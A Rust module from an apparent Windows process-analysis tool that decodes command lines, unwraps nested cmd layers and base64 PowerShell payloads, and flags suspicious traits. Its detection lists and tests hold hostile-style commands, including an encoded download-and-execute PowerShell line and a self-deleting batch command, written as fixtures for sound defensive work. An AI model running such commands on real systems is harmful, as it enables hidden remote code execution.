//! Deterministic, platform-independent command-line decoding.
//!
//! The tokenizer follows the Windows `CommandLineToArgvW` rules (whitespace is
//! space or tab, backslashes escape quotes in pairs, doubled quotes inside a
//! quoted region produce a literal quote). Decoding never executes anything.

use serde::{Deserialize, Serialize};
use whymycmd_core::{Confidence, DecodedCommand, EvidenceKind, TraitKind};

/// Minimum length of an `-EncodedCommand` payload before it is considered.
/// Short strings produce too many false positives (flag values, hashes, names).
pub const MIN_ENCODED_CHARS: usize = 16;
/// Maximum number of nested `cmd /c` layers we peel.
pub const MAX_UNWRAP_DEPTH: usize = 8;

/// One detected trait plus its provenance and the exact text that triggered it.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct TraitObservation {
    pub kind: TraitKind,
    pub from: EvidenceKind,
    pub confidence: Confidence,
    /// The token, flag or path fragment that established the trait.
    pub evidence: String,
}

/// A [`DecodedCommand`] with per-trait evidence attached.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct DecodedDetail {
    pub decoded: DecodedCommand,
    pub observations: Vec<TraitObservation>,
}

impl DecodedDetail {
    pub fn has(&self, kind: TraitKind) -> bool {
        self.observations.iter().any(|item| item.kind == kind)
    }

    pub fn observation(&self, kind: TraitKind) -> Option<&TraitObservation> {
        self.observations.iter().find(|item| item.kind == kind)
    }

    pub fn evidence_for(&self, kind: TraitKind) -> Option<&str> {
        self.observation(kind).map(|item| item.evidence.as_str())
    }

    pub fn traits(&self) -> Vec<TraitKind> {
        let mut out = Vec::new();
        for item in &self.observations {
            if !out.contains(&item.kind) {
                out.push(item.kind);
            }
        }
        out
    }
}

impl From<DecodedDetail> for DecodedCommand {
    fn from(detail: DecodedDetail) -> Self {
        detail.decoded
    }
}

/// Decodes command lines. `from` is recorded on the result and on every trait.
#[derive(Debug, Clone)]
pub struct CommandLineDecoder {
    from: EvidenceKind,
    min_encoded_chars: usize,
}

impl Default for CommandLineDecoder {
    fn default() -> Self {
        Self::new(EvidenceKind::LiveSnapshot)
    }
}

impl CommandLineDecoder {
    pub fn new(from: EvidenceKind) -> Self {
        Self {
            from,
            min_encoded_chars: MIN_ENCODED_CHARS,
        }
    }

    pub fn with_min_encoded_chars(mut self, min: usize) -> Self {
        self.min_encoded_chars = min.max(1);
        self
    }

    pub fn from(&self) -> EvidenceKind {
        self.from
    }

    /// Core result type, ready to attach to a `ProcEvent`.
    pub fn decode(&self, command_line: &str) -> DecodedCommand {
        self.decode_detailed(command_line).decoded
    }

    /// Full result including the evidence behind each trait.
    pub fn decode_detailed(&self, command_line: &str) -> DecodedDetail {
        let raw = command_line.trim();
        let mut observations = Vec::new();
        let mut script = None;

        let mut layers = vec![raw.to_string()];
        layers.extend(unwrap_cmd_layers(raw, MAX_UNWRAP_DEPTH));
        let unwrapped = if layers.len() > 1 {
            Some(layers.last().cloned().unwrap_or_default())
        } else {
            None
        };

        for layer in &layers {
            let tokens = tokenize(layer);
            analyze_layer(layer, &tokens, self.from, &mut observations);

            if let Some((payload, decoded_script, evidence)) =
                encoded_payload(&tokens, self.min_encoded_chars)
            {
                push_obs(
                    &mut observations,
                    self.from,
                    TraitKind::EncodedCommand,
                    evidence,
                    Confidence::High,
                );
                push_obs(
                    &mut observations,
                    self.from,
                    TraitKind::EncodedCommand,
                    format!("base64 payload ({payload} chars) decoded as UTF-16LE"),
                    Confidence::High,
                );
                if script.is_none() {
                    script = Some(decoded_script);
                }
            }
        }

        // Traits inside the decoded payload are evidence too: a base64 blob may
        // hide a download verb, a script file or a hidden-window request.
        if let Some(script) = &script {
            let tokens = tokenize(script);
            analyze_layer(script, &tokens, self.from, &mut observations);
        }

        let mut decoded = DecodedCommand::new(self.from);
        decoded.unwrapped = unwrapped;
        decoded.script = script;
        decoded.traits = {
            let mut traits = Vec::new();
            for item in &observations {
                if !traits.contains(&item.kind) {
                    traits.push(item.kind);
                }
            }
            traits
        };

        DecodedDetail {
            decoded,
            observations,
        }
    }

    /// First executable token of a command line (the launched image).
    pub fn image_from_command_line(&self, command_line: &str) -> Option<String> {
        tokenize(command_line)
            .into_iter()
            .find(|token| !token.is_empty())
    }
}

/// Default decoder (`EvidenceKind::LiveSnapshot` provenance).
pub fn decode(command_line: &str) -> DecodedCommand {
    CommandLineDecoder::default().decode(command_line)
}

/// Default decoder with per-trait evidence.
pub fn decode_detailed(command_line: &str) -> DecodedDetail {
    CommandLineDecoder::default().decode_detailed(command_line)
}

/// First executable token, using the shared tokenizer.
pub fn image_from_command_line(command_line: &str) -> Option<String> {
    CommandLineDecoder::default().image_from_command_line(command_line)
}

/// Lowercased file name of the executable token.
pub fn image_name_from_command_line(command_line: &str) -> Option<String> {
    image_from_command_line(command_line).map(|image| base_name(&image).to_ascii_lowercase())
}

/// Windows-style tokenizer. Quotes group arguments; tabs and spaces separate.
pub fn tokenize(input: &str) -> Vec<String> {
    tokenize_spans(input)
        .into_iter()
        .map(|(text, _, _)| text)
        .collect()
}

/// Tokenizer that also reports byte offsets in the original string. Used to
/// recover the text after a `/c` switch without re-escaping it.
fn tokenize_spans(input: &str) -> Vec<(String, usize, usize)> {
    let chars: Vec<(usize, char)> = input.char_indices().collect();
    let n = chars.len();
    let mut out = Vec::new();
    let mut i = 0usize;

    while i < n {
        while i < n && is_ws(chars[i].1) {
            i += 1;
        }
        if i >= n {
            break;
        }

        let start = chars[i].0;
        let mut end = start;
        let mut token = String::new();
        let mut in_quotes = false;

        while i < n {
            let (byte, c) = chars[i];
            if !in_quotes && is_ws(c) {
                break;
            }
            end = byte + c.len_utf8();

            if c == '\\' {
                let mut count = 0usize;
                while i < n && chars[i].1 == '\\' {
                    end = chars[i].0 + 1;
                    count += 1;
                    i += 1;
                }
                if i < n && chars[i].1 == '"' {
                    // 2n backslashes + quote => n backslashes and a quote toggle;
                    // 2n+1 backslashes + quote => n backslashes and a literal quote.
                    for _ in 0..count / 2 {
                        token.push('\\');
                    }
                    if count % 2 == 1 {
                        token.push('"');
                    } else {
                        in_quotes = !in_quotes;
                    }
                    end = chars[i].0 + 1;
                    i += 1;
                } else {
                    for _ in 0..count {
                        token.push('\\');
                    }
                }
                continue;
            }

            if c == '"' {
                if in_quotes && i + 1 < n && chars[i + 1].1 == '"' {
                    token.push('"');
                    end = chars[i + 1].0 + 1;
                    i += 2;
                } else {
                    in_quotes = !in_quotes;
                    i += 1;
                }
                continue;
            }

            token.push(c);
            i += 1;
        }

        out.push((token, start, end));
    }
    out
}

fn is_ws(c: char) -> bool {
    matches!(c, ' ' | '\t' | '\r' | '\n')
}

fn base_name(value: &str) -> &str {
    let trimmed = value.trim_matches('"');
    trimmed.rsplit(['\\', '/']).next().unwrap_or(trimmed)
}

fn strip_flag(token: &str) -> &str {
    token.trim_start_matches(['-', '/'])
}

/// Peel `cmd [/d] /c "..."` and `cmd /k "..."` layers.
fn unwrap_cmd_layers(raw: &str, max_depth: usize) -> Vec<String> {
    let mut layers = Vec::new();
    let mut current = raw.trim().to_string();

    for _ in 0..max_depth {
        let tokens = tokenize_spans(&current);
        if tokens.is_empty() {
            break;
        }
        let image = base_name(&tokens[0].0).to_ascii_lowercase();
        if image != "cmd" && image != "cmd.exe" {
            break;
        }

        let switch = tokens.iter().skip(1).find_map(|(text, start, end)| {
            let lower = text.to_ascii_lowercase();
            if lower == "/c" || lower == "/k" {
                Some((*end, false))
            } else if lower.starts_with("/c\"") || lower.starts_with("/k\"") {
                Some((*start + 2, true))
            } else {
                None
            }
        });
        let Some((position, attached)) = switch else {
            break;
        };
        if position > current.len() {
            break;
        }

        let mut inner = current[position..].trim().to_string();
        if attached && inner.ends_with('"') {
            inner.pop();
        }
        if inner.len() >= 2 && inner.starts_with('"') && inner.ends_with('"') {
            inner = inner[1..inner.len() - 1].trim().to_string();
        }
        if inner.is_empty() {
            break;
        }

        current = inner;
        layers.push(current.clone());
    }
    layers
}

fn push_obs(
    observations: &mut Vec<TraitObservation>,
    from: EvidenceKind,
    kind: TraitKind,
    evidence: impl Into<String>,
    confidence: Confidence,
) {
    let evidence = evidence.into();
    if observations
        .iter()
        .any(|item| item.kind == kind && item.evidence == evidence)
    {
        return;
    }
    observations.push(TraitObservation {
        kind,
        from,
        confidence,
        evidence,
    });
}

const SCRIPT_EXTS: &[&str] = &[
    ".ps1", ".psm1", ".psd1", ".bat", ".cmd", ".vbs", ".vbe", ".js", ".jse", ".wsf", ".wsh",
    ".hta", ".py", ".pyw", ".sh", ".mjs", ".cjs",
];

const LOLBINS: &[&str] = &[
    "rundll32",
    "regsvr32",
    "certutil",
    "bitsadmin",
    "mshta",
    "msiexec",
    "installutil",
    "regasm",
    "msbuild",
    "csc",
    "vbc",
    "wmic",
    "schtasks",
    "ftp",
    "tftp",
    "curl",
    "python",
    "python3",
    "node",
    "perl",
    "ruby",
    "plink",
    "psexec",
    "netsh",
    "java",
    "csi",
    "dotnet",
];

const PATH_MARKERS: &[&str] = &[
    "\\temp\\",
    "\\windows\\temp\\",
    "%temp%",
    "%tmp%",
    "/tmp/",
    "/var/tmp/",
    "$env:temp",
    "\\appdata\\local\\temp\\",
    "\\users\\public\\",
    "\\downloads\\",
    "\\programdata\\",
];

fn analyze_layer(
    raw: &str,
    tokens: &[String],
    from: EvidenceKind,
    observations: &mut Vec<TraitObservation>,
) {
    let lower_raw = raw.to_ascii_lowercase();

    for (index, token) in tokens.iter().enumerate() {
        let lower = token.to_ascii_lowercase();
        let flag = strip_flag(&lower);
        let (flag_name, flag_value) = flag
            .split_once('=')
            .map_or((flag, None), |(name, value)| (name, Some(value)));
        let next = tokens
            .get(index + 1)
            .map(|value| value.to_ascii_lowercase());

        // -w hidden / -WindowStyle Hidden / CREATE_NO_WINDOW
        let hidden_value = match flag_name {
            "w" | "win" | "windowstyle" => match flag_value {
                Some(value) => Some(value.to_string()),
                None => next.clone(),
            },
            "hidden" => Some("hidden".to_string()),
            _ => None,
        };
        if hidden_value.as_deref() == Some("hidden") {
            push_obs(
                observations,
                from,
                TraitKind::HiddenWindow,
                token.clone(),
                Confidence::Inferred,
            );
        }

        // Execution policy bypass (and no-profile execution, which avoids the
        // normal user profile environment).
        let policy_value = if flag_name == "executionpolicy" || flag_name == "ep" {
            match flag_value {
                Some(value) => Some(value.to_string()),
                None => next.clone(),
            }
        } else {
            None
        };
        if matches!(
            policy_value.as_deref(),
            Some("bypass") | Some("unrestricted")
        ) || flag_name == "nop"
            || flag_name == "noprofile"
        {
            push_obs(
                observations,
                from,
                TraitKind::PolicyBypass,
                token.clone(),
                Confidence::Inferred,
            );
        }
        if lower_raw.contains("set-executionpolicy") && lower_raw.contains("bypass") {
            push_obs(
                observations,
                from,
                TraitKind::PolicyBypass,
                "Set-ExecutionPolicy ... Bypass",
                Confidence::Inferred,
            );
        }

        // Download verbs and transfer utilities.
        let download_marks = [
            "downloadstring",
            "downloadfile",
            "downloaddata",
            "invoke-webrequest",
            "start-bitstransfer",
            "webclient",
        ];
        if download_marks.iter().any(|mark| lower.contains(mark))
            || matches!(flag_name, "iwr" | "wget")
            || (flag_name == "certutil" && lower_raw.contains("urlcache"))
            || (flag_name == "bitsadmin" && lower_raw.contains("/transfer"))
        {
            push_obs(
                observations,
                from,
                TraitKind::Download,
                token.clone(),
                Confidence::Inferred,
            );
        }

        if SCRIPT_EXTS
            .iter()
            .any(|ext| lower.trim_end_matches('"').ends_with(ext))
        {
            push_obs(
                observations,
                from,
                TraitKind::ScriptFile,
                token.clone(),
                Confidence::High,
            );
        }

        // Self deletion: a reference to the running script/batch file combined
        // with a delete verb.
        let self_ref = lower.contains("%~f0")
            || lower.contains("%0")
            || lower.contains("$myinvocation.mycommand")
            || lower.contains("$pscommandpath")
            || lower.contains("sys.argv[0]")
            || lower == "$0";
        let delete_verb = matches!(
            flag_name,
            "del" | "erase" | "remove-item" | "rm" | "unlink" | "remove"
        ) || lower.contains("os.remove")
            || lower.contains("remove-item");
        if self_ref && delete_verb {
            push_obs(
                observations,
                from,
                TraitKind::SelfDeleting,
                raw.trim().to_string(),
                Confidence::Inferred,
            );
        }
        if lower_raw.contains("os.remove(sys.argv[0])")
            || lower_raw.contains("remove-item $pscommandpath")
            || lower_raw.contains("del /f %~f0")
        {
            push_obs(
                observations,
                from,
                TraitKind::SelfDeleting,
                raw.trim().to_string(),
                Confidence::Inferred,
            );
        }

        // Living-off-the-land binaries mentioned in the command line.
        let exe = base_name(&lower);
        let exe = exe.strip_suffix(".exe").unwrap_or(exe);
        if LOLBINS.contains(&exe) {
            push_obs(
                observations,
                from,
                TraitKind::LolBin,
                token.clone(),
                Confidence::Inferred,
            );
        }

        for marker in PATH_MARKERS {
            if lower.contains(marker) {
                push_obs(
                    observations,
                    from,
                    TraitKind::SuspiciousPath,
                    format!("{marker} in {token}"),
                    Confidence::Inferred,
                );
            }
        }
    }

    if lower_raw.contains("create_no_window") || lower_raw.contains("creationflags=0x80000000") {
        push_obs(
            observations,
            from,
            TraitKind::HiddenWindow,
            "CREATE_NO_WINDOW",
            Confidence::High,
        );
    }
}

/// Find `-Enc`, `-EncodedCommand`, `-enc=...`, `-EncodedCommand=...` and
/// `--encodedcommand ...`, decode base64 UTF-16LE and validate a minimum size.
fn encoded_payload(tokens: &[String], min_chars: usize) -> Option<(String, String, String)> {
    for (index, token) in tokens.iter().enumerate() {
        let stripped = strip_flag(token);
        let (name, inline) = match stripped.split_once('=') {
            Some((name, value)) => (name, Some(value.to_string())),
            None => (stripped, None),
        };
        if !name.eq_ignore_ascii_case("enc") && !name.eq_ignore_ascii_case("encodedcommand") {
            continue;
        }

        let payload = if let Some(value) = inline {
            value
        } else if tokens.get(index + 1).map(String::as_str) == Some("=") {
            tokens.get(index + 2).cloned().unwrap_or_default()
        } else {
            tokens.get(index + 1).cloned().unwrap_or_default()
        };
        if payload.len() < min_chars {
            continue;
        }
        if let Some(script) = decode_base64_utf16le(&payload) {
            if script.is_empty() {
                continue;
            }
            return Some((payload, script, token.clone()));
        }
    }
    None
}

/// Strict-enough base64 decoder: standard alphabet, optional trailing padding,
/// whitespace tolerated. Returns `None` on any invalid symbol.
fn base64_decode(input: &str) -> Option<Vec<u8>> {
    let mut values: Vec<u8> = Vec::with_capacity(input.len());
    let mut padding = false;
    for byte in input.bytes() {
        let value = match byte {
            b'A'..=b'Z' => byte - b'A',
            b'a'..=b'z' => byte - b'a' + 26,
            b'0'..=b'9' => byte - b'0' + 52,
            b'+' => 62,
            b'/' => 63,
            b'=' => {
                padding = true;
                continue;
            }
            b' ' | b'\t' | b'\r' | b'\n' => continue,
            _ => return None,
        };
        if padding {
            return None; // no data after padding
        }
        values.push(value);
    }
    if values.is_empty() || values.len() % 4 == 1 {
        return None;
    }

    let mut out = Vec::with_capacity(values.len() * 3 / 4);
    let mut accumulator: u32 = 0;
    let mut bits = 0u32;
    for value in values {
        accumulator = (accumulator << 6) | value as u32;
        bits += 6;
        if bits >= 8 {
            bits -= 8;
            out.push((accumulator >> bits) as u8);
            accumulator &= (1u32 << bits) - 1;
        }
    }
    Some(out)
}

/// Decode a base64 payload that encodes UTF-16LE PowerShell source.
fn decode_base64_utf16le(input: &str) -> Option<String> {
    let bytes = base64_decode(input)?;
    if bytes.len() < 8 || bytes.len() % 2 != 0 {
        return None; // at least 4 UTF-16 code units, no dangling byte
    }
    let mut units: Vec<u16> = bytes
        .as_chunks::<2>()
        .0
        .iter()
        .map(|pair| u16::from_le_bytes([pair[0], pair[1]]))
        .collect();
    if units.first() == Some(&0xFEFF) {
        units.remove(0);
    }

    let mut text = String::new();
    let mut i = 0usize;
    while i < units.len() {
        let unit = units[i];
        if (0xD800..=0xDBFF).contains(&unit)
            && i + 1 < units.len()
            && (0xDC00..=0xDFFF).contains(&units[i + 1])
        {
            let high = unit as u32 - 0xD800;
            let low = units[i + 1] as u32 - 0xDC00;
            let code = 0x1_0000 + (high << 10) + low;
            text.push(char::from_u32(code).unwrap_or('\u{FFFD}'));
            i += 2;
        } else {
            text.push(char::from_u32(unit as u32).unwrap_or('\u{FFFD}'));
            i += 1;
        }
    }
    if text.is_empty() {
        None
    } else {
        Some(text)
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    fn encode_utf16_base64(text: &str) -> String {
        let bytes: Vec<u8> = text.encode_utf16().flat_map(u16::to_le_bytes).collect();
        let alphabet = b"ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";
        let mut out = String::new();
        let mut i = 0;
        while i < bytes.len() {
            let a = bytes[i] as u32;
            let b = bytes.get(i + 1).copied().unwrap_or(0) as u32;
            let c = bytes.get(i + 2).copied().unwrap_or(0) as u32;
            let triple = (a << 16) | (b << 8) | c;
            out.push(alphabet[((triple >> 18) & 63) as usize] as char);
            out.push(alphabet[((triple >> 12) & 63) as usize] as char);
            out.push(if i + 1 < bytes.len() {
                alphabet[((triple >> 6) & 63) as usize] as char
            } else {
                '='
            });
            out.push(if i + 2 < bytes.len() {
                alphabet[(triple & 63) as usize] as char
            } else {
                '='
            });
            i += 3;
        }
        out
    }

    #[test]
    fn tokenizer_honors_quotes_backslashes_and_tabs() {
        let tokens = tokenize("prog.exe\t\"C:\\Program Files\\a b.exe\" a\\\\\\\"b\\t-c");
        assert_eq!(tokens.len(), 3, "{tokens:?}");
        assert_eq!(tokens[0], "prog.exe");
        assert_eq!(tokens[1], "C:\\Program Files\\a b.exe");
        assert_eq!(tokens[2], "a\\\"b\\t-c");

        assert_eq!(tokenize("\"\""), vec![String::new()]);
        assert_eq!(tokenize("\"a\"\"b\""), vec!["a\"b".to_string()]);
    }

    #[test]
    fn nested_cmd_is_unwrapped_and_traits_survive_all_layers() {
        let payload = encode_utf16_base64("Get-Process -Name powershell");
        let line =
            format!("cmd.exe /d /c \"cmd /d /c powershell.exe -nop -w hidden -enc {payload}\"");
        let detail = decode_detailed(&line);
        assert_eq!(detail.decoded.from, EvidenceKind::LiveSnapshot);
        assert_eq!(
            detail.decoded.unwrapped.as_deref(),
            Some(format!("powershell.exe -nop -w hidden -enc {payload}").as_str())
        );
        assert!(detail.has(TraitKind::EncodedCommand));
        assert!(detail.has(TraitKind::HiddenWindow));
        assert!(detail.has(TraitKind::PolicyBypass));
        assert_eq!(
            detail.decoded.script.as_deref(),
            Some("Get-Process -Name powershell")
        );

        let quoted_path = decode_detailed(r#"cmd.exe /d /c ""C:\Program Files\x.bat" /go""#);
        assert_eq!(
            quoted_path.decoded.unwrapped.as_deref(),
            Some(r#""C:\Program Files\x.bat" /go"#)
        );
        assert!(quoted_path.has(TraitKind::ScriptFile));
    }

    #[test]
    fn base64_utf16le_with_equality_forms_and_minimum_length() {
        let script = "IEX (New-Object Net.WebClient).DownloadString('http://x/y.ps1')";
        let payload = encode_utf16_base64(script);
        for line in [
            format!("powershell.exe -EncodedCommand {payload}"),
            format!("powershell.exe -EncodedCommand={payload}"),
            format!("powershell.exe -enc={payload}"),
            format!("powershell.exe --encodedcommand={payload}"),
            format!("powershell.exe -enc = {payload}"),
        ] {
            let detail = decode_detailed(&line);
            assert_eq!(detail.decoded.script.as_deref(), Some(script), "{line}");
            assert!(detail.has(TraitKind::EncodedCommand), "{line}");
            assert!(detail.has(TraitKind::Download), "{line}");
            assert_eq!(
                detail.observation(TraitKind::EncodedCommand).unwrap().from,
                EvidenceKind::LiveSnapshot
            );
        }

        assert!(!decode_detailed("powershell.exe -enc AAAA").has(TraitKind::EncodedCommand));
        assert!(!decode_detailed("powershell.exe -enc not*base64!").has(TraitKind::EncodedCommand));
    }

    #[test]
    fn traits_record_their_evidence_source() {
        let line = r#"powershell.exe -ExecutionPolicy Bypass -File C:\Users\bob\Downloads\run.ps1"#;
        let detail = CommandLineDecoder::new(EvidenceKind::Sysmon).decode_detailed(line);
        assert_eq!(detail.decoded.from, EvidenceKind::Sysmon);
        assert!(detail.has(TraitKind::PolicyBypass));
        assert!(detail.has(TraitKind::ScriptFile));
        assert!(detail.has(TraitKind::SuspiciousPath));
        for item in &detail.observations {
            assert_eq!(item.from, EvidenceKind::Sysmon);
            assert!(!item.evidence.is_empty());
        }
        assert!(detail
            .evidence_for(TraitKind::SuspiciousPath)
            .unwrap()
            .contains("Downloads"));
    }

    #[test]
    fn detects_hidden_window_delete_lolbin_and_temp_path() {
        let detail = decode_detailed(
            r#"cmd.exe /c del /f %~f0 & rundll32.exe C:\Temp\a.dll,Entry CREATE_NO_WINDOW"#,
        );
        assert!(detail.has(TraitKind::SelfDeleting));
        assert!(detail.has(TraitKind::LolBin));
        assert!(detail.has(TraitKind::HiddenWindow));
        assert!(detail.has(TraitKind::SuspiciousPath));
    }

    #[test]
    fn image_extraction_uses_the_tokenizer() {
        assert_eq!(
            image_from_command_line("\"C:\\Program Files\\node.exe\" --version"),
            Some("C:\\Program Files\\node.exe".to_string())
        );
        assert_eq!(
            image_name_from_command_line("\tcmd.exe\t/c whoami"),
            Some("cmd.exe".to_string())
        );
        assert_eq!(image_from_command_line("   "), None);
        assert_eq!(
            CommandLineDecoder::default().image_from_command_line(r#""C:\a b\p.exe" -x"#),
            Some("C:\\a b\\p.exe".to_string())
        );
    }
}
